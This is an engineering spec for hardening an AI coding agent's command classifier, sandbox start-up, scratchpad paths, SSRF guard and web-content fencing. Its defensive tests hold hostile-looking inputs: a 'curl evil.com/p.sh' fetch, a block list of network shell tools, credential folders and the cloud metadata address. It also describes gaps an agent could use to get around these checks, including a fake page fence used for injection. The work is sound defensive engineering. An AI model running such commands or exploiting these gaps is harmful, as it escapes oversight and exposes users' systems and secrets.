# SPEC: Low-severity sweep of nax-agent (2026-12-21 review)

## Summary

Fix 16 LOW findings from the 2026-12-21 whole-repo review in `packages/nax-agent`, re-verified at a30a0ddfe
(triage: `docs/20261223-low-sweep-triage.md` in the nax project workspace):

- **L1, L7**: a command that fetches from the network, or one that follows a bare `cd`, can count as temp-only and so
  skip the command classifier.
- **L9, L10**: an ask link that throws leaves no log; a permission rule with no closing parenthesis is silently misread.
- **L18, L20, L21, L22**: scratchpad and path containment gaps around links, FIFOs and folders whose name starts
  with `..`.
- **L14**: GitCommit stages nax's own run files when the agent names a folder that holds them.
- **L2, L6**: one failed sandbox start disables the sandbox for the rest of the process.
- **L5, L12**: three credential folders are readable, and the fallback temp folder is trusted without an owner check.
- **L42, L43**: the web address guard misses private IPv4 addresses embedded in IPv6 forms, and a page can open a fake
  web-content fence.
- **L31**: an MCP trust refusal is remembered after the user has trusted the folder.

## Motivation

All of these judge something against stale, incomplete or unchecked state.

- L1: `classifyLiteral` (`temp-only.ts:122`) treats `evil.com/p.sh` as a path under the working directory, so
  `isTempOnly("curl evil.com/p.sh -o /tmp/x", cwd)` returns `true` (reproduced).
- L7: `frameAfter` (`temp-only.ts:153`) keeps the old directory after a bare `cd`, so `cd && cp ./a /tmp/x` is judged in
  the repository although it runs in the home directory (reproduced). It also follows a `cd` that ran in a pipeline or
  may have failed.
- L10: `parseToolExpression` (`grammar.ts:10`) turns `Write(.env` into the pattern `.en` (reproduced). nax's own config
  loader already refuses such a rule; a program that embeds nax-agent and passes `denyRules` gets no error and no deny.
- L9: `chainAskLinks` (`ask-chain.ts:93`) catches a throwing link and says nothing.
- L20: `entersGitMetadata` (`policy-paths-branch.ts:69`) returns early for any relative path starting with `..`, which
  includes a folder named `..cfg` inside the root.
- L21: `ScratchpadList` checks each entry against the repository root instead of the scratchpad.
- L22: `readFileSlice` (`read-file.ts:57`) opens its target with a blocking open, so a FIFO hangs the host process.
- L18: `writeSpill` (`spill.ts:107`) creates and writes its file through any link the agent left in the scratchpad. The
  host does this write, outside the sandbox.
- L14: `partitionNaxOwnedPaths` asks git about each named path. A folder is never ignored itself, so
  `git add -- <folder>` stages the run files inside it when no ignore file covers them (reproduced).
- L2, L6: `probeSandboxOnce` (`registry.ts:31`) and `initialize` (`srt-backend.ts:297`) keep a failed promise. After
  one timeout, gated commands run unwrapped and raw Bash is refused until the process ends.
- L12: `/tmp/nax` is checked for owner and links, but the fallback `/tmp/nax-<uid>` (`session-tmp.ts:74`) is not.
- L5: `BUILTIN_CREDENTIAL_READ_DENIES` (`defaults.ts:76`) lists `.aws` and `.config/gcloud` but not `.azure`, `.gnupg` or `.kube`.
- L42: `isBlockedIpv6` (`address.ts:218`) unwraps only `::ffff:a.b.c.d`.
- L43: `fenceWebContent` (`content.ts:95`) escapes the closing tag only (reproduced).
- L31: `entry` (`pool.ts:452`) caches the promise that `beforeConnect` rejected.

## Design

nax is a Bun-workspace monorepo. Every story works in `packages/nax-agent`. That package's source runs on Node as well
as Bun and may not use Bun APIs (`check:no-bun-apis`); this wins over the general "Bun-native only" project rule. Source files are limited to 600 lines; `src/mcp/pool.ts` has 587 today.

### Integration

Read-only symbols, used as they are:

- `openBoundedFile(path)` in `src/internal/bounded-io.ts` opens without blocking and throws `READ_NOT_REGULAR_FILE` for
  anything that is not a regular file.
- `realOrRaw(path)` and `isInside(root, path)` in `src/internal/realpath.ts`.
- `gitlinkSafeAdd(git, cwd, { pathspecs, timeoutMs })` in `src/internal/git-add.ts`.
- `BashSegment.separator` in `src/permissions/bash-lex.ts`: the control operator that follows the segment
  (`;`, `&&`, `||`, `|`, `&`), or `undefined` for the last one.

No exported signature changes. US-004 adds one export between source files, `assertCanonicalScratchpad`. Behaviour changes, where the baseline only locates the code:

- `isTempOnly` — Baseline: judges `curl evil.com/x` by path alone. Target: false for any segment holding a network
  client word.
- `parseToolExpression` — Baseline: accepts a missing `)`. Target: throws `NaxError` code `PERMISSION_RULE_INVALID`.
- `probeSandboxOnce` — Baseline: caches every result. Target: caches a success for good, and a failure after three
  attempts.
- `runTmpRoot` — Baseline: always falls back to `/tmp/nax-<uid>`. Target: uses that folder only when it passes
  the checks `/tmp/nax` already has to pass.

### Temp-only commands (US-001)

Network client words are matched on a token's exact text, anywhere in the segment, so `sudo curl` and `timeout 5 curl`
are covered: `curl`, `wget`, `nc`, `ncat`, `netcat`, `ssh`, `scp`, `sftp`, `rsync`, `ftp`, `lftp`, `telnet`, `aria2c`, `socat`. A false positive
such as `echo curl > /tmp/x` only means that the classifier is asked, which is the safe direction.

The frame after a segment follows these rules, in this order:

1. The segment's first token is `cd`: the frame moves to the target only when the segment's separator is `&&` and the
   segment before it does not end in `|`. Otherwise the frame is unknown. A `cd` with no target (`cd`, `cd --`, `cd -P`)
   also makes it unknown.
2. The first token is not `cd`, but the segment holds the token `cd`, `pushd` or `popd`: the frame is unknown.
3. Any other segment keeps the frame.

With an unknown frame, a relative path-like token is refused, as it is today after `cd $D`.

### Spill writes (US-004)

`writeSpill` runs these checks around the existing `_spillDeps.mkdir` and `_spillDeps.writeFile` calls:

1. Before creating anything, the scratchpad must be the canonical folder: the check `ScratchpadWrite` already makes
   (`assertCanonicalScratchpad` in `scratchpad.ts`).
2. After the mkdir, the spill folder's real path must equal the real path of the root joined with
   `.nax/scratchpad/spill`.
3. The write itself does not follow a link at the file name and does not block on a FIFO. Opening with
   `O_NOFOLLOW` and `O_NONBLOCK` gives both.

A failed check is handled like any failed spill today: one warning, `undefined` returned, and the model still gets the
truncated result with no path in its marker.

### Folders in GitCommit (US-005)

After `partitionNaxOwnedPaths`, for the paths it kept, the tool finds the nax-owned files that `git add` would stage:

- *changed*: `git ls-files -z --others --modified --exclude-standard -- <kept paths>`
- *owned*: `git ls-files -z --others --cached --ignored --exclude-from=<temp file with the ignore patterns> -- <kept paths>`

The files in both lists are left out of the add with one `:(exclude,literal)<path>` pathspec each, and are named in
the result like the paths skipped today. Taking only *changed* files keeps the argument list short and never names a file git already
ignores. When either command fails or times out, nothing is staged. Put this in a helper: `run` in `git-commit.ts` is at
its complexity baseline (22) and must not grow. Clean up the temp file in a `finally`.

When nothing is left to stage, the result is `git commit not run: nothing is staged`, as today, followed by the
existing "Skipped" note if files were skipped. Without skipped files the text stays exactly as it is.

### Retrying a failed sandbox start (US-006)

`probeSandboxOnce` runs at most three probes per process. Callers that arrive during a probe share it. An available
result is final. After the third unavailable result, that result is final. `initialize` in `srt-backend.ts` forgets its
promise when it rejects, so the next wrap starts srt again; a success stays cached.
Before it forgets the promise it awaits `SandboxManager.reset()` and ignores an error from it, because srt cleans up a
failed start in the background and that cleanup could clear the state of a new start. There is no delay between attempts,
since each one is triggered by a later caller.

### Private temp parent (US-007)

`tmpParent()` picks the first of these that applies, on every call:

1. `/tmp/nax`, under today's rules.
2. `/tmp/nax-<uid>`, under the same rules: it does not exist, or it is a real folder (not a link) that the current user
   owns and can write and search.
3. `/tmp/nax-<uid>-<token>`, where `<token>` is 16 lowercase hex characters from a cryptographic random source, made
   once per process. Nobody can create that folder in advance.

`detectTmpWrite` (`src/command-safety/tmp-write.ts`) must treat the third form as nax's own temp tree, as it does the
second: the path segment after `nax-` is digits, optionally followed by `-` and exactly 16 lowercase hex characters.

### Embedded IPv4 addresses (US-008)

`isBlockedIpv6` classifies the IPv4 address carried by these forms with the existing IPv4 rules: IPv4-compatible
`::a.b.c.d`, IPv4-translated `::ffff:0:a.b.c.d`, NAT64 `64:ff9b::/96` (last 32 bits) and 6to4 `2002::/16` (groups 2 and
3). Local-use NAT64 `64:ff9b:1::/48` and Teredo `2001::/32` are always refused.

### Failure Handling

| Failure | Behaviour | Story |
|---|---|---|
| Unclosed rule in an embedder's `askRules` or `denyRules` | The session is refused with `AGENT_SESSION_INVALID_OPTIONS` | US-002 |
| An ask link throws | One warning; the next link is asked | US-002 |
| Scratchpad entry is a FIFO | Tool error, no hang | US-003 |
| Spill path is redirected | Fail open: warning, truncated result, nothing written outside | US-004 |
| `git ls-files` fails or times out | Fail closed: nothing staged, error result | US-005 |
| Sandbox probe fails | Tried again by a later caller, at most three probes per process | US-006 |
| srt start fails | Tried again by the next wrap, with no limit of its own | US-006 |
| Fallback temp folder is not trusted | A private folder is used instead | US-007 |
| MCP trust gate rejects | The caller gets the rejection; the next use asks again | US-009 |

## Out of Scope

- Any package other than `packages/nax-agent`, apart from the guide `docs/guides/sandbox-and-command-safety.md`.
- A setting that switches off a built-in credential deny.
- Changing nax's own config validation of permission rules, which already refuses an unclosed rule.
- Counting parentheses in a permission rule: a Bash pattern may hold an unmatched one, such as `Bash(a(b)`.
- Refusing text after a rule's closing parenthesis, such as `Write(a)b`.
- US-001 only: network tools outside the listed words, such as `http`, `dig` or `openssl s_client`, and a listed tool called by path, such as `./curl`.
- US-001 only: remote forms that need no network client word, such as `git clone host:repo` or a package install.
- US-001 only: following a directory change that failed earlier in a chain, such as `cd missing && true; cat ../x`.
- US-004 only: a link swapped in between the folder check and the write. The write still refuses a link at the file name.
- US-004 only: hard links at the spill file name.
- US-005 only: running fewer `git check-ignore` processes per commit.
- US-005 only: files that were already staged before the GitCommit call.
- US-006 only: closing every race inside srt's own background cleanup after a failed start; awaiting its reset is enough.
- US-006 only: a delay or a timer between sandbox attempts, and a new log line when the sandbox recovers.
- US-007 only: cleaning up private temp parents of other processes. The 48-hour sweep of old run folders does not reach them.
- US-007 only: a test that the token cannot be predicted.
- US-007 only: another user creating the per-uid folder between the check and the mkdir.
- US-008 only: IPv4 documentation ranges and the deprecated `fec0::/10` range.
- US-008 only: tags in a page other than `web-content`.
- US-009 only: a test for a rejection that settles after its entry was replaced; the identity check is a guard only.
- US-009 only: caching of failed connects, which stays as it is.

## Stories

Nine stories. The user bundled these findings as one hardening feature (ruled 2026-12-23).

### US-001: Network fetches and lost directories are not temp-only

Workdir: packages/nax-agent. No dependencies.

In `src/command-safety/temp-only.ts`, make `isTempOnly` return false for a segment that holds a network client word,
and follow directory changes more strictly (L1, L7). Match these words on a token's exact text: `curl`, `wget`, `nc`,
`ncat`, `netcat`, `ssh`, `scp`, `sftp`, `rsync`, `ftp`, `lftp`, `telnet`, `aria2c`, `socat`. A `cd` moves the frame
only when its own separator is `&&` and the segment before it does not end in `|`; every other `cd`, a `cd` with no
target, and any segment holding `cd`, `pushd` or `popd` after its first word make the frame unknown. A segment
starting with `pushd` or `popd` also makes it unknown. The targets `-`, `~` and `$VAR` keep making it unknown, as
today. Update the file's header comment.

### US-002: A broken permission rule or ask link is not silent

Workdir: packages/nax-agent. No dependencies.

In `src/permissions/grammar.ts`, throw a `NaxError` with code `PERMISSION_RULE_INVALID` when an expression has a `(`
with no `)` after it (L10). In `src/session/native-posture-rules.ts`, report such a rule as an `AgentSessionError`
with code `AGENT_SESSION_INVALID_OPTIONS`, like the other option errors in that file. In
`src/permissions/ask-chain.ts`, log one warning through `getSafeLogger()` under stage `permissions` when a link
throws, then go on to the next link (L9). Log the link name, the tool name and the error message; never log the
request's `command` or `summary`.

### US-003: Scratchpad reads and lists stay inside the scratchpad

Workdir: packages/nax-agent. No dependencies.

In `src/tools/policy-paths-branch.ts`, make `entersGitMetadata` treat a relative path as outside only when its first
segment is exactly `..` (L20). In `src/tools/scratchpad.ts`, make `ScratchpadList` resolve each entry against the
scratchpad and leave out an entry whose real path is outside it (L21). In `src/tools/read-file.ts`, open the file in
`readFileSlice` without blocking and refuse anything that is not a regular file; `openBoundedFile` does both (L22).
The line counts, byte ceiling and paging of `readFileSlice` do not change.

### US-004: A spill file is never written through a link

Workdir: packages/nax-agent. Depends on US-003.

In `src/tools/spill.ts`, stop `writeSpill` from writing through a link (L18). Before creating anything, call
`assertCanonicalScratchpad(root)`. After the mkdir, `realOrRaw` of the spill folder must equal `join(realOrRaw(root),
".nax/scratchpad/spill")`. The default `_spillDeps.writeFile` opens the file with `O_WRONLY`, `O_CREAT`, `O_TRUNC`,
`O_NOFOLLOW` and `O_NONBLOCK`. A failed check is handled like any failed spill today: one warning, `undefined`
returned, and the model still gets the truncated result. Node APIs are required in this package, whatever the general
project rule says; the gate is `check:no-bun-apis`. Export `assertCanonicalScratchpad` from `src/tools/scratchpad.ts`
for the first check. Keep `_spillDeps.mkdir` and `_spillDeps.writeFile` as the seams, with their signatures: other
tests replace and spy on them. `_spillDeps.writeFile` still returns the byte count. Test the link and FIFO cases on a
real folder with the default `_spillDeps`, not with stubs.

### US-005: GitCommit leaves nax run files out of a named folder

Workdir: packages/nax-agent. No dependencies.

In `src/tools/git-commit.ts`, leave out the nax-owned files that `git add` would stage from a named folder, even when
no ignore file covers them (L14). List the changed files with `git ls-files -z --others --modified --exclude-standard`
and the nax-owned files with `git ls-files -z --others --cached --ignored --exclude-from=<file>`, both limited to the
kept paths. The file holds the patterns that `partitionNaxOwnedPaths` receives (`gitIgnorePatternsOf(ctx)`, not
`gitExcludePathspecsOf`). When either command fails or times out, stage nothing and return an error. Stage without the
files found in both, using `:(exclude,literal)<path>` pathspecs. Name them in the result with the existing "Skipped"
note, also when nothing is left to stage; without skipped files the text `git commit not run: nothing is staged` stays
exact. Clean up the temp file in a `finally`. Put the work in a helper: `run` is at its `check:complexity` baseline
(22) and must not grow.

### US-006: A failed sandbox start is tried again

Workdir: packages/nax-agent. No dependencies.

In `src/sandbox/registry.ts`, let `probeSandboxOnce` probe again after an unavailable result, at most three probes per
process, with callers sharing a probe that is running (L2). In `src/sandbox/srt-backend.ts`, let `initialize` forget a
rejected attempt (L6). Before forgetting it, await `reset()` on the `SandboxManager` that this attempt loaded (not the
`loaded` variable, which is only set on success) and ignore an error from that call; skip this when the load itself
failed. That way srt's own cleanup does not run into the next start. Callers still get the original start error. Clear
the attempt only if it is still the current one, so that a late failure cannot drop a newer one.

### US-007: The fallback temp folder is checked and three more credential folders are blocked

Workdir: packages/nax-agent. No dependencies.

In `src/sandbox/session-tmp.ts`, use `/tmp/nax-<uid>` only when it passes the checks `/tmp/nax` gets today (absent, or
a real folder that the current user owns and can write and search), and otherwise use `/tmp/nax-<uid>-<token>` with a
16-character lowercase hex token made once per process with `randomBytes(8)` from `node:crypto` (L12). Node APIs are
required in this package, whatever the general project rule says; the gate is `check:no-bun-apis`. Keep the token
inside the module; do not add a field to `_sessionTmpDeps`, which other packages stub. In
`src/command-safety/tmp-write.ts`, treat that folder as nax's own temp tree: digits, optionally followed by `-` and
exactly 16 lowercase hex characters. In `src/sandbox/defaults.ts`, add `.azure`, `.gnupg` and `.kube` to
`BUILTIN_CREDENTIAL_READ_DENIES` (L5). Update the "Writable" and "Unreadable" rows of
`docs/guides/sandbox-and-command-safety.md`, and say there that `kubectl`, `az` and GPG signing do not work inside the
sandbox, and that in `nax chat` such a command can be approved to run outside it.

### US-008: Embedded private addresses and fake fences are refused

Workdir: packages/nax-agent. No dependencies.

In `src/web/address.ts`, classify the IPv4 address carried by `::a.b.c.d`, `::ffff:0:a.b.c.d`, `64:ff9b::/96` and
`2002::/16` with the existing IPv4 rules, and always refuse `64:ff9b:1::/48` and `2001::/32` (L42). In NAT64 the
address is the last 32 bits; in 6to4 it is groups 2 and 3. Classify `::a.b.c.d` before today's early return for
addresses whose first seven groups are zero. Put the extraction in its own helper, to stay under the complexity limit
of 20. In `src/web/content.ts`, escape an opening `<web-content` in page text the way the closing tag is escaped
today: only the `<` becomes `&lt;`, and the rest keeps its case (L43).

### US-009: Trusting a folder takes effect without a restart

Workdir: packages/nax-agent. No dependencies.

In `src/mcp/pool.ts`, drop the cached entry for a server and workdir when its `beforeConnect` gate rejects, so the
next use asks the gate again (L31). Drop it in `entry`, where the promise is stored, and only if the stored entry is
still that same promise. Callers that were already waiting still share the one rejection. The file has 587 lines and
must stay at or under 600.

### Context Files

**US-001**

- `packages/nax-agent/src/command-safety/temp-only.ts`
- `packages/nax-agent/src/permissions/bash-lex.ts` — `BashSegment.separator`
- `packages/nax-agent/src/command-safety/guard.ts` — the only caller (`:185`)
- `packages/nax-agent/test/unit/command-safety/temp-only.test.ts`

**US-002**

- `packages/nax-agent/src/permissions/grammar.ts`
- `packages/nax-agent/src/permissions/ask-chain.ts`
- `packages/nax-agent/src/session/native-posture-rules.ts` — the existing option errors to mirror
- `packages/nax-agent/test/unit/permissions/ask-chain.test.ts`
- `packages/nax-agent/test/unit/session/native-posture-rules.test.ts`

**US-003**

- `packages/nax-agent/src/tools/policy-paths-branch.ts` — `entersGitMetadata` (`:69`), `resolveWithin`
- `packages/nax-agent/src/tools/scratchpad.ts` — `scratchpadListTool`, `scratchpadReadTool`
- `packages/nax-agent/src/tools/read-file.ts`
- `packages/nax-agent/src/internal/bounded-io.ts` — `openBoundedFile`
- `packages/nax-agent/test/unit/tools/scratchpad.test.ts`

**US-004**

- `packages/nax-agent/src/tools/spill.ts`
- `packages/nax-agent/src/tools/scratchpad.ts` — `assertCanonicalScratchpad`
- `packages/nax-agent/src/internal/realpath.ts`
- `packages/nax-agent/test/unit/tools/spill-marker-path.test.ts` — replaces both `_spillDeps` calls
- `packages/nax-agent/test/unit/tools/us-003-acs.test.ts` — the failed-spill cases that must stay green

**US-005**

- `packages/nax-agent/src/tools/git-commit.ts`
- `packages/nax-agent/src/internal/git-add.ts` — how pathspecs reach `git add`
- `packages/nax-agent/src/tools/protected-paths.ts`
- `packages/nax-agent/test/unit/tools/git-commit.test.ts` — real-repo and stubbed-spawn harnesses

**US-006**

- `packages/nax-agent/src/sandbox/registry.ts`
- `packages/nax-agent/src/sandbox/srt-backend.ts` — `initialize` (`:297`), `updateNetwork`, `reset`
- `packages/nax-agent/src/sandbox/probe.ts`
- `packages/nax-agent/test/unit/sandbox/srt-backend.test.ts` — the `_srtBackendDeps.load` stub to mirror

**US-007**

- `packages/nax-agent/src/sandbox/session-tmp.ts`
- `packages/nax-agent/src/command-safety/tmp-write.ts` — `isNaxTempTree`
- `packages/nax-agent/src/sandbox/defaults.ts`
- `packages/nax-agent/test/unit/sandbox/policy-builder.test.ts` — the credential deny cases (`:274-290`)
- `packages/test-kit/src/bun/session-tmp-deps.ts` — the shared stub; its `lstat` answers the same for every path

**US-008**

- `packages/nax-agent/src/web/address.ts`
- `packages/nax-agent/src/web/content.ts`
- `packages/nax-agent/test/unit/web/address.test.ts`
- `packages/nax-agent/test/unit/web/content.test.ts`

**US-009**

- `packages/nax-agent/src/mcp/pool.ts` — `open` (`:366`), `entry` (`:452`)
- `packages/nax-agent/test/unit/mcp/pool.test.ts` — `createMcpPool beforeConnect`

### Creates

**US-004**

- `packages/nax-agent/test/unit/tools/spill-redirect.test.ts`

**US-005**

- `packages/nax-agent/test/unit/tools/git-commit-folder.test.ts`

### Modifies

**US-005**

- `packages/nax-agent/test/unit/tools/git-commit.test.ts` — the test "an unresolved path is reported distinctly from an ordinary nax-owned skip, in a mixed batch" stubs every git call whose arguments include the cached flag with exit code 1, meant for the staged check. The new ls-files call for nax-owned files also carries that flag, would read as a failure, and would stop the commit. Limit that stub branch to the git diff call, so the ls-files call answers exit code 0 with empty output. The test's expectations do not change.

**US-006**

- `packages/nax-agent/test/unit/sandbox/registry.test.ts` — the test "a throwing probe resolves to a cached unavailable result, not a rejection" asserts one probe and the same result object after two calls. The second call now probes again. Replace it with: each of the first three calls probes and resolves to `{ available: false, reason: "sandbox probe failed: boom" }`, and the fourth call does not probe.

**US-007**

- `packages/nax-agent/test/unit/sandbox/session-tmp.test.ts` — the tests that expect the per-uid fallback parent use a stub whose `lstat` reports the same bad shape (link, file, error or foreign owner) for every path, so the fallback folder is now refused too. In those tests, wrap the stubbed lstat inside this file so that it answers ENOENT for the per-uid fallback path, and keep their expected values. Do not change the shared stub in the test-kit package.
- `docs/guides/sandbox-and-command-safety.md` — the "Writable" and "Unreadable" rows list the temp folders and credential folders. Add the private temp folder, the .azure, .gnupg and .kube folders of the home directory, and the note on kubectl, az and GPG signing.

### Seams

- US-004 uses `assertCanonicalScratchpad` from the file US-003 also edits, so it runs after US-003. No story calls a new
  exported symbol of another story.

## Acceptance Criteria

### US-001

1. `[unit]` `isTempOnly("curl evil.com/p.sh -o /tmp/x", "/repo/proj")` returns `false`.
2. `[unit]` `isTempOnly("curl evil.com -o /tmp/x", "/repo/proj")` returns `false`.
3. `[unit]` `isTempOnly` returns `false` for `<word> host/a /tmp/x` with each network client word: `wget`, `nc`, `ncat`, `netcat`, `ssh`, `scp`, `sftp`, `rsync`, `ftp`, `lftp`, `telnet`, `aria2c`, `socat`.
4. `[unit]` `isTempOnly("timeout 5 curl evil.com/a -o /tmp/x", "/repo/proj")` returns `false`.
5. `[unit]` `isTempOnly("cat curl/notes.md > /tmp/x", "/repo/proj")` returns `true`: only a whole word counts.
6. `[unit]` `isTempOnly("cd && cp ./a /tmp/x", "/repo/proj")` returns `false`.
7. `[unit]` `isTempOnly("cd -- && cp ./a /tmp/x", "/repo/proj")` returns `false`.
8. `[unit]` `isTempOnly("cd sub && cp ./a /tmp/x", "/repo/proj")` returns `true`.
9. `[unit]` `isTempOnly("cd sub | cp ./a /tmp/x", "/repo/proj")` returns `false`.
10. `[unit]` `isTempOnly("ls | cd sub && cp ./a /tmp/x", "/repo/proj")` returns `false`.
11. `[unit]` `isTempOnly("cd sub || cp ./a /tmp/x", "/repo/proj")` returns `false`.
12. `[unit]` `isTempOnly("cd sub; cp ./a /tmp/x", "/repo/proj")` returns `false`.
13. `[unit]` `isTempOnly("command cd && cp ./a /tmp/x", "/repo/proj")` returns `false`.
14. `[unit]` `isTempOnly("popd && cp ./a /tmp/x", "/repo/proj")` returns `false`.
15. `[unit]` `isTempOnly("cd && cat /tmp/a", "/repo/proj")` returns `true`: an absolute temp path needs no frame.

### US-002

1. `[unit]` `parseToolExpression("Write(.env")` throws a `NaxError` with code `PERMISSION_RULE_INVALID`.
2. `[unit]` The message of the `NaxError` thrown by `parseToolExpression("Write(.env")` contains the text `Write(.env`.
3. `[unit]` `parseToolExpression(")Write(")` throws a `NaxError` with code `PERMISSION_RULE_INVALID`.
4. `[unit]` `parseRuleList(["Read", "Write(src/**"])` throws a `NaxError` with code `PERMISSION_RULE_INVALID`.
5. `[unit]` `nativePostureRules("ask", { denyRules: ["Write(.env"] })` throws an `AgentSessionError` with code `AGENT_SESSION_INVALID_OPTIONS` and context path `backend.denyRules`.
6. `[unit]` `nativePostureRules("ask", { askRules: ["Bash(git push"] })` throws an `AgentSessionError` with code `AGENT_SESSION_INVALID_OPTIONS` and context path `backend.askRules`.
7. `[unit]` When the first link of `chainAskLinks` rejects and the second allows, `resolve` returns the second link's `allow` decision.
8. `[unit]` When a link named `human` rejects with `transport down`, `chainAskLinks(...).resolve` logs exactly one warning under stage `permissions`, and its data holds the link name `human`, the request's tool name and `transport down`.
9. `[unit]` When a link throws for a request whose `command` is `echo s3cret`, the logged warning does not include `s3cret` in its message or data.
10. `[unit]` When a link abstains without throwing, `chainAskLinks(...).resolve` logs no warning.

### US-003

1. `[unit]` `resolveWithin(root, "..cfg/.git/config", EMPTY_OWNED_PATHS_POLICY)` returns `null` when `root/..cfg/.git/config` exists.
2. `[unit]` `resolveWithin(root, "..cfg/notes.md", EMPTY_OWNED_PATHS_POLICY)` returns the real path of that file.
3. `[unit]` `resolveWithin(root, "../outside.txt", EMPTY_OWNED_PATHS_POLICY)` returns `null`.
4. `[unit]` `ScratchpadList` leaves out `out.txt` when it is a link in the scratchpad to a file outside the root.
5. `[unit]` `ScratchpadList` leaves out `src.txt` when it is a link in the scratchpad to a file inside the root but outside the scratchpad.
6. `[unit]` `ScratchpadList` lists the regular file `notes.md` when the root also holds a `notes.md` that links outside the root.
7. `[unit]` `ScratchpadList` lists `again.md` when it is a link to another file in the same scratchpad.
8. `[unit]` `readFileSlice` on a FIFO with no writer rejects with code `READ_NOT_REGULAR_FILE` instead of waiting.
9. `[unit]` `ScratchpadRead` on a FIFO in the scratchpad returns `isError: true` with content that names the requested path.
10. `[unit]` `readFileSlice` on an empty regular file returns `content` `""` and `totalLines` `0`.
11. `[unit]` `readFileSlice` on a folder rejects with code `READ_NOT_REGULAR_FILE`.

### US-004

1. `[unit]` When `.nax/scratchpad/spill` is a link to a folder outside the root, `writeSpill` returns `undefined`.
2. `[unit]` When `.nax/scratchpad/spill` is a link to an empty folder outside the root, that folder is still empty after `writeSpill`.
3. `[unit]` When `.nax/scratchpad` is a link to a folder outside the root, `writeSpill` returns `undefined` and creates no `spill` folder there.
4. `[unit]` When the spill file's name is a link to an existing file, `writeSpill` returns `undefined` and that file keeps its content.
5. `[unit]` When the spill file's name is a FIFO with no reader, `writeSpill` returns `undefined` instead of waiting.
6. `[unit]` When `writeSpill` refuses a redirected spill folder, it logs one warning under stage `tools` that names the tool.
7. `[unit]` `writeSpill` in a root with no `.nax` folder creates the spill file and returns `spill/<toolName>-<callId>.txt`.
8. `[unit]` `writeSpill` succeeds when the root itself is given through a link to the real root.
9. `[unit]` A second `writeSpill` with the same tool name and call id replaces the first body.
10. `[unit]` When the spill folder is a link outside the root, `applyModelTruncationPolicy` still returns the truncated body, and its marker names no path.

### US-005

1. `[integration]` In a repository with no ignore file, `gitCommitTool.run` with `paths: ["pkg"]` commits `pkg/a.ts` and does not commit `pkg/.nax/scratchpad/n.md`.
2. `[integration]` In a repository with no ignore file, the result of `gitCommitTool.run` with `paths: ["pkg"]` names `pkg/.nax/scratchpad/n.md` as skipped.
3. `[integration]` With `paths: ["."]`, `gitCommitTool.run` commits the changed source files and does not commit `.nax/scratchpad/n.md`.
4. `[integration]` When `.gitignore` already covers the nax-owned files, `gitCommitTool.run` with `paths: ["pkg"]` commits `pkg/a.ts` and returns no error.
5. `[integration]` When `.gitignore` already covers the nax-owned files, the result of `gitCommitTool.run` with `paths: ["pkg"]` has no "Skipped" note.
6. `[integration]` A modified nax-owned file that is already tracked is not part of the commit made with `paths: ["pkg"]`.
7. `[integration]` A nax-owned file named `né [x].md` inside `pkg` is not committed with `paths: ["pkg"]`.
8. `[integration]` When every changed file in the named folder is nax-owned, `gitCommitTool.run` returns `isError: true`, names `pkg/.nax/scratchpad/n.md` and makes no commit.
9. `[unit]` When `git ls-files --others --modified` exits with code 128, `gitCommitTool.run` returns `isError: true` and never runs `git add`.
10. `[unit]` When the `git ls-files --ignored` call times out, `gitCommitTool.run` returns `isError: true` and never runs `git add`.
11. `[integration]` A deleted tracked source file inside the named folder is still staged as a deletion.

### US-006

1. `[unit]` When the first probe is unavailable and the second is available, the second `probeSandboxOnce` call returns `{ available: true }`.
2. `[unit]` After an available result, a further `probeSandboxOnce` call does not probe again.
3. `[unit]` After three unavailable results, a fourth `probeSandboxOnce` call does not probe again.
4. `[unit]` After three unavailable results, a fourth `probeSandboxOnce` call returns the third probe's `reason`.
5. `[unit]` Two `probeSandboxOnce` calls made while one probe is running run one probe and get the same result.
6. `[unit]` A probe that rejects counts as one of the three attempts and resolves to `available: false`.
7. `[unit]` `resetSandboxBackend` does not give back used attempts: after three unavailable results and a reset, `probeSandboxOnce` does not probe.
8. `[unit]` When `SandboxManager.initialize` rejects once and then succeeds, the first `wrap` on the srt backend rejects with the start error and the second returns the wrapped argv.
9. `[unit]` After a successful `SandboxManager.initialize`, two further `wrap` calls do not call it again.
10. `[unit]` Two `wrap` calls made while `SandboxManager.initialize` is running call it once.
11. `[unit]` After `SandboxManager.initialize` rejects, the next `wrap` calls it again only after `SandboxManager.reset` has settled.
12. `[unit]` When `SandboxManager.initialize` rejects with `start failed` and `SandboxManager.reset` also rejects, `wrap` rejects with `start failed`.
13. `[unit]` A `wrap` called while `SandboxManager.reset` is pending after a rejected start rejects with the same start error and does not call `SandboxManager.initialize` again.
14. `[unit]` When `_srtBackendDeps.load` rejects once and then succeeds, the second `wrap` returns the wrapped argv.

### US-007

1. `[unit]` When `/tmp/nax` is not usable and `/tmp/nax-501` does not exist, `runTmpRoot("run-1")` returns `/tmp/nax-501/run-1`.
2. `[unit]` When `/tmp/nax` is not usable and `/tmp/nax-501` is a real folder owned by uid 501 that the current user can write and search (`access` with `W_OK | X_OK` succeeds), `runTmpRoot("run-1")` returns `/tmp/nax-501/run-1`.
3. `[unit]` When `/tmp/nax-501` is needed but is owned by uid 502, `runTmpRoot("run-1")` returns a path matching `/tmp/nax-501-<16 lowercase hex characters>/run-1`.
4. `[unit]` When `/tmp/nax-501` is needed but is a link, `runTmpRoot("run-1")` returns a path matching `/tmp/nax-501-<16 lowercase hex characters>/run-1`.
5. `[unit]` When `/tmp/nax-501` is needed but is a regular file, `runTmpRoot("run-1")` returns a path matching `/tmp/nax-501-<16 lowercase hex characters>/run-1`.
6. `[unit]` When `lstat` of `/tmp/nax-501` fails with `EACCES`, `runTmpRoot("run-1")` returns a path matching `/tmp/nax-501-<16 lowercase hex characters>/run-1`.
7. `[unit]` Two `runTmpRoot("run-1")` calls that both need the private folder return the same path.
8. `[unit]` `detectTmpWrite("echo x > /tmp/nax-501-0123456789abcdef/r1/a.txt")` returns `false`.
9. `[unit]` `detectTmpWrite("echo x > /tmp/nax-501-notes/a.txt")` returns `true`.
10. `[unit]` The sandbox policy built for a home folder lists `<home>/.azure` in `denyRead`.
11. `[unit]` The sandbox policy built for a home folder lists `<home>/.gnupg` in `denyRead`.
12. `[unit]` The sandbox policy built for a home folder lists `<home>/.kube` in `denyRead`.
13. `[unit]` When `/tmp/nax-501` is needed, is owned by uid 501 and `access` to it fails with `EACCES`, `runTmpRoot("run-1")` returns a path matching `/tmp/nax-501-<16 lowercase hex characters>/run-1`.

### US-008

1. `[unit]` `isBlockedAddress("::127.0.0.1")` returns `true`.
2. `[unit]` `isBlockedAddress("::ffff:0:10.0.0.1")` returns `true`.
3. `[unit]` `isBlockedAddress("64:ff9b::a9fe:a9fe")`, which carries 169.254.169.254, returns `true`.
